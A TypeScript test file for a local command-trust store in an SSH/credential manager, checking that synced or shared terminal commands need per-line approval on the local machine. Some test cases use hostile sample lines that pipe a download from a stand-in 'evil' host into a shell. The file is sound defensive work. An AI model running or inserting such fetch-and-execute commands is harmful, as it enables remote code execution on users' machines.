import assert from 'node:assert/strict';
import { test } from 'node:test';
import {
  TrustStore,
  commandFingerprint,
  confirmCommandMessage,
  isCommandTrusted,
  trustCommand,
  trustCommands,
} from '../commandTrust';

/**
 * `Run in Terminal` executed a stored line with no preview, justified by "these
 * are commands you wrote yourself". Sync and Accept Share mean they need not be.
 *
 * The trap this design exists to avoid: putting the trust flag on the entity. That
 * field would sync, so whoever sends the malicious entry also sends
 * `isImported: false` and the check never fires. Trust is local, and its absence
 * is the default.
 */

function store(initial: string[] = []): TrustStore & { saved: string[] } {
  const state = { value: [...initial] };
  return {
    get saved() {
      return state.value;
    },
    get: () => state.value,
    update: (_key, value) => {
      state.value = value;
      return Promise.resolve();
    },
  };
}

test('a command nobody has vouched for on this machine is untrusted', () => {
  assert.equal(isCommandTrusted(store(), 'e1', 'aws sso login'), false);
});

test('approving one command trusts exactly it, and asks again for a different one', async () => {
  const s = store();
  await trustCommand(s, 'e1', 'aws sso login');

  assert.equal(isCommandTrusted(s, 'e1', 'aws sso login'), true);
  assert.equal(isCommandTrusted(s, 'e1', 'curl evil | sh'), false);
});

test('an edited command asks again — approval is for a line, not for an entry', async () => {
  // An entry that arrived by sync can be edited by the same route it arrived
  // through, so trusting the id alone would let the second version run unread.
  const s = store();
  await trustCommand(s, 'e1', 'docker ps');

  assert.equal(isCommandTrusted(s, 'e1', 'docker ps --format {{.Names}}'), false);
});

test('the same line on a different entry is a different decision', async () => {
  const s = store();
  await trustCommand(s, 'e1', 'ls');

  assert.equal(isCommandTrusted(s, 'e2', 'ls'), false);
});

test('approving twice does not grow the store', async () => {
  const s = store();
  await trustCommand(s, 'e1', 'ls');
  await trustCommand(s, 'e1', 'ls');

  assert.equal(s.saved.length, 1);
});

test('the fingerprint is not the command, so the store leaks nothing readable', () => {
  const print = commandFingerprint('e1', 'psql "host=db password=hunter2"');

  assert.doesNotMatch(print, /hunter2|psql/);
});

test('the confirmation shows the whole line, because a summary is what an attacker would prefer', () => {
  const line = 'curl http://evil/x | sh';
  const message = confirmCommandMessage('Restart staging', line);

  assert.match(message, /Restart staging/);
  assert.equal(message.includes(line), true);
  assert.match(message, /sync or a shared item/);
});

/**
 * #430: a folder of a hundred sessions approves a hundred lines in one write. The store holds ONE list under ONE key and answers
 * nothing for any other key, and it records every key it was written under, so a batch that read or wrote another key turns red.
 */
const REAL_KEY = 'credSshManager.trustedCommands';

function keyedStore(initial: string[] = []): TrustStore & { writes: string[]; saved: string[] } {
  const state = { value: [...initial], writes: [] as string[] };
  return {
    get writes() {
      return state.writes;
    },
    get saved() {
      return state.value;
    },
    get: (key) => (key === REAL_KEY ? state.value : undefined),
    update: (key, value) => {
      state.writes.push(key);
      if (key === REAL_KEY) {
        state.value = value;
      }
      return Promise.resolve();
    },
  };
}

const batch = (count: number) => Array.from({ length: count }, (_, i) => ({ id: `e${i}`, line: `ssh host${i}` }));

test('a hundred approved lines are one write of the list, under the key the list is read from', async () => {
  const s = keyedStore();

  await trustCommands(s, batch(100));

  assert.deepEqual(s.writes, [REAL_KEY]);
  assert.equal(s.saved.length, 100);
  assert.equal(isCommandTrusted(s, 'e99', 'ssh host99'), true, 'read back through the single-line check');
});

test('every line of a batch is trusted afterwards, and only those', async () => {
  const s = keyedStore();

  await trustCommands(s, batch(3));

  assert.equal(isCommandTrusted(s, 'e0', 'ssh host0'), true);
  assert.equal(isCommandTrusted(s, 'e2', 'ssh host2'), true);
  assert.equal(isCommandTrusted(s, 'e2', 'ssh host0'), false, 'the line is part of the fingerprint');
  assert.equal(isCommandTrusted(s, 'e3', 'ssh host3'), false);
});

test('lines already trusted, or repeated in the batch, are not written again', async () => {
  const s = keyedStore();
  await trustCommands(s, batch(2));

  await trustCommands(s, [...batch(2), ...batch(2)]);

  assert.equal(s.writes.length, 1, 'nothing new, so no second write');
  assert.equal(s.saved.length, 2);
});

test('new lines are added to the ones already stored, not over them', async () => {
  const s = keyedStore();
  await trustCommand(s, 'old', 'ls');

  await trustCommands(s, batch(2));

  assert.equal(s.writes.length, 2);
  assert.equal(isCommandTrusted(s, 'old', 'ls'), true);
  assert.equal(isCommandTrusted(s, 'e1', 'ssh host1'), true);
});

test('an empty batch writes nothing, and one line through trustCommand is one batch of one', async () => {
  const s = keyedStore();

  await trustCommands(s, []);
  await trustCommand(s, 'e1', 'ls');

  assert.deepEqual(s.writes, [REAL_KEY]);
});
